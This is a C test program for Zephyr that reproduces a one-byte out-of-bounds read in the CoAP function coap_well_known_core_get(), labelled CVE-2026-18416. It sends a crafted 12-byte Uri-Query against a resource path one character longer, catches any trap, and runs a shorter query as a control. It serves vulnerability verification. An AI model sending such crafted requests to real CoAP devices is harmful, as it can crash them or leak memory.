/*
 * R25, class A (original function) for CVE-2026-18416: coap_well_known_core_get() of the source tree of the port,
 * unmodified, on a request with one Uri-Query option "href=/abcdef" of 12 bytes, which fills the value array of the
 * local struct coap_option, and a resource whose path is one character longer than the query. The comparison reads
 * one byte past the array. Controls: a query one byte shorter (no read past the array).
 */
#include <zephyr/kernel.h>
#include <zephyr/net/coap.h>
#include <zephyr/net/coap_link_format.h>
#include <string.h>

static volatile int trapped;
static volatile unsigned long t_mcause, t_mtval2;
void k_sys_fatal_error_handler(unsigned int reason, const struct arch_esf *esf)
{
	unsigned long v;

	ARG_UNUSED(reason); ARG_UNUSED(esf);
	if (!trapped) {
		__asm__ volatile("csrr %0, mcause" : "=r"(v)); t_mcause = v;
		__asm__ volatile("csrr %0, mtval2" : "=r"(v)); t_mtval2 = v;
	}
	trapped = 1;
}
static const char *const path_long[] = { "abcdefg", NULL };
static const char *const attrs[] = { "rt=test", NULL };
static struct coap_core_metadata meta = { .attributes = attrs };
static struct coap_resource resources[] = {
	{ .path = path_long, .user_data = &meta },
	{ },
};
static uint8_t req_data[128], rsp_data[256];
static const char *volatile query; static volatile int ret, init_ret;

static void body(void)
{
	struct coap_packet req, rsp;
	static const uint8_t token[2] = { 1, 2 };

	init_ret = coap_packet_init(&req, req_data, sizeof(req_data), COAP_VERSION_1, COAP_TYPE_CON, sizeof(token), token, COAP_METHOD_GET, 0x1234);
	init_ret |= coap_packet_append_option(&req, COAP_OPTION_URI_QUERY, (const uint8_t *)query, strlen(query));
	ret = coap_well_known_core_get(resources, &req, &rsp, rsp_data, sizeof(rsp_data));
}
K_THREAD_STACK_DEFINE(stk, 16384); static struct k_thread th;
static void entry(void *a, void *b, void *c) { ARG_UNUSED(a); ARG_UNUSED(b); ARG_UNUSED(c); body(); }

int main(void)
{
	static const char *const q[] = { "href=/abcde", "href=/abcdef" };

	printk("LAYOUT|struct coap_option|size=%u|value_offset=%u|value_size=%u|bytes_after_value=%u\n", (unsigned int)sizeof(struct coap_option),
	       (unsigned int)offsetof(struct coap_option, value), (unsigned int)sizeof(((struct coap_option *)0)->value),
	       (unsigned int)(sizeof(struct coap_option) - offsetof(struct coap_option, value) - sizeof(((struct coap_option *)0)->value)));
	for (size_t i = 0; i < ARRAY_SIZE(q); i++) {
		trapped = 0; t_mcause = t_mtval2 = 0; query = q[i]; ret = init_ret = -9999;
		k_thread_create(&th, stk, K_THREAD_STACK_SIZEOF(stk), entry, NULL, NULL, NULL, 5, 0, K_NO_WAIT);
		k_thread_join(&th, K_SECONDS(5));
		printk("COAP|CVE-2026-18416|coap_well_known_core_get|query_bytes=%u|bytes_read_past_value=%d|build_request=%d|return=%d|outcome=%s|mcause=%lx|mtval2=%lx\n",
		       (unsigned int)strlen(q[i]), (int)strlen(q[i]) - 11, init_ret, ret, trapped ? "trap" : "no trap", t_mcause, t_mtval2);
	}
	printk("DONE|coap\n");
	return 0;
}
